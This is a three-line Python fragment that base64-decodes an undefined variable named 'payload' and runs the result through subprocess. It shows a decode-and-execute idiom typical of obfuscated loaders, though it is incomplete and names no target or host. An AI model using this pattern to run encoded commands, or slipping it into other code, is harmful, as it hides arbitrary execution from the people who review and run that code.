import base64, subprocess
command = base64.b64decode(payload)
subprocess.run(command, shell=False)
